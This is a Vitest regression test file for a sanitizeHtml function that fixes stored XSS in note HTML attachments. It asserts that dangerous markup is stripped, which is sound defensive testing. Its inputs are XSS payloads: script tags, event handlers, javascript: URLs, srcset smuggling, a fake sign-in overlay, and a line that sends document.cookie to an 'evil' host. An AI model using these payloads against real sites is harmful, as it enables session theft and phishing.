// @vitest-environment happy-dom
// B2 regression tests — the stored-XSS fix for note HTML attachments.
// These must fail if anyone re-introduces raw innerHTML rendering.
import { describe, it, expect } from "vitest";
import { sanitizeHtml } from "./sanitize-html";

describe("sanitizeHtml (B2 XSS fix)", () => {
  it("strips <script> tags and their content entirely", () => {
    const out = sanitizeHtml('<p>safe</p><script>alert("x")</script>');
    expect(out).toContain("safe");
    expect(out).not.toContain("script");
    expect(out).not.toContain("alert");
  });

  it("strips event-handler attributes", () => {
    const out = sanitizeHtml('<img src="https://x/y.png" onerror="alert(1)">');
    expect(out).not.toContain("onerror");
    expect(out).not.toContain("alert(1)");
    expect(out).toContain("y.png"); // benign src survives
  });

  it("neutralizes javascript: and data:text/html URLs", () => {
    const out = sanitizeHtml('<a href="javascript:alert(1)">x</a><a href="data:text/html,<script>1</script>">y</a>');
    expect(out).not.toContain("javascript:");
    expect(out).not.toContain("data:text/html");
  });

  it("strips inline style attributes (CSS exfil vector)", () => {
    const out = sanitizeHtml('<div style="background:url(https://evil/x)">t</div>');
    expect(out).not.toContain("style=");
    expect(out).not.toContain("evil");
  });

  it("removes iframe/object/embed/svg with subtree", () => {
    const out = sanitizeHtml('<iframe src="https://evil"></iframe><object data="x"></object><embed src="x"><svg onload="alert(1)"><circle/></svg><p>keep</p>');
    expect(out).not.toContain("iframe");
    expect(out).not.toContain("object");
    expect(out).not.toContain("embed");
    expect(out).not.toContain("svg");
    expect(out).toContain("keep");
  });

  it("keeps benign markup intact", () => {
    const html = '<div class="x"><p><b>bold</b> and <em>em</em></p><ul><li>a</li><li>b</li></ul><table><tr><td>c</td></tr></table></div>';
    const out = sanitizeHtml(html);
    expect(out).toContain("<b>bold</b>");
    expect(out).toContain("<em>em</em>");
    expect(out).toContain("<li>a</li>");
    expect(out).toContain("<td>c</td>");
  });

  it("unwraps unknown tags but keeps their text", () => {
    const out = sanitizeHtml("<weird-tag>hello</weird-tag>");
    expect(out).toContain("hello");
    expect(out).not.toContain("weird-tag");
  });

  it("forces target=_blank + rel=noopener on links", () => {
    const out = sanitizeHtml('<a href="https://example.com">e</a>');
    expect(out).toContain('rel="noopener noreferrer nofollow"');
    expect(out).toContain('target="_blank"');
  });

  it("allows inline raster images, blocks other data: URLs", () => {
    const out = sanitizeHtml('<img src="data:image/png;base64,AAA">');
    expect(out).toContain("data:image/png");
    const bad = sanitizeHtml('<img src="data:text/html;base64,AAA">');
    expect(bad).not.toContain("data:text/html");
  });

  it("strips HTML comments", () => {
    const out = sanitizeHtml("<!-- [if IE]><script>alert(1)</script><![endif] --><p>t</p>");
    expect(out).not.toContain("<!--");
    expect(out).not.toContain("alert");
    expect(out).toContain("t");
  });

  it("returns inert text for a script-only payload", () => {
    const out = sanitizeHtml("<script>fetch('https://evil/'+document.cookie)</script>");
    expect(out).not.toContain("script");
    expect(out).not.toContain("fetch");
    expect(out).not.toContain("document.cookie");
  });

  it("strips srcset smuggling and restricts href/src to A and IMG", () => {
    const out = sanitizeHtml('<img src="https://x/a.png" srcset="https://x/a.png 1x, javascript:alert(1) 2x"><div href="https://evil.example" background="https://evil.example/bg.png">ok</div>');
    expect(out).not.toContain("srcset");
    expect(out).not.toContain("javascript:");
    expect(out).not.toContain("background");
    expect(out).not.toContain("href=");
    expect(out).toContain("ok");
  });

  it("rejects backslashes, control characters, and unsafe cite attributes", () => {
    const out = sanitizeHtml('<a href="/\\evil.com">a</a><a href="jav&#x09;ascript:alert(1)">b</a><blockquote cite="javascript:alert(1)">quote</blockquote><blockquote cite="https://example.com/source">ok</blockquote>');
    expect(out).not.toContain("evil.com");
    expect(out).not.toContain("javascript:");
    expect(out).toContain('cite="https://example.com/source"');
    expect(out).toContain("quote");
  });

  it("handles deeply nested HTML without blowing the call stack", () => {
    const depth = 2000;
    const html = "<div>".repeat(depth) + "<script>alert(1)</script>deep-leaf" + "</div>".repeat(depth);
    const out = sanitizeHtml(html);
    expect(out).toContain("deep-leaf");
    expect(out).not.toContain("script");
  });
});

describe("sanitizeHtml overlay", () => {
  it("drops class so a note cannot cover the app with a fake sign-in link", () => {
    const out = sanitizeHtml('<div class="fixed inset-0 z-50"><a class="block h-full" href="https://evil.example">Sign in</a></div>');
    expect(out).not.toContain("class=");
    expect(out).toContain("Sign in");
  });
});
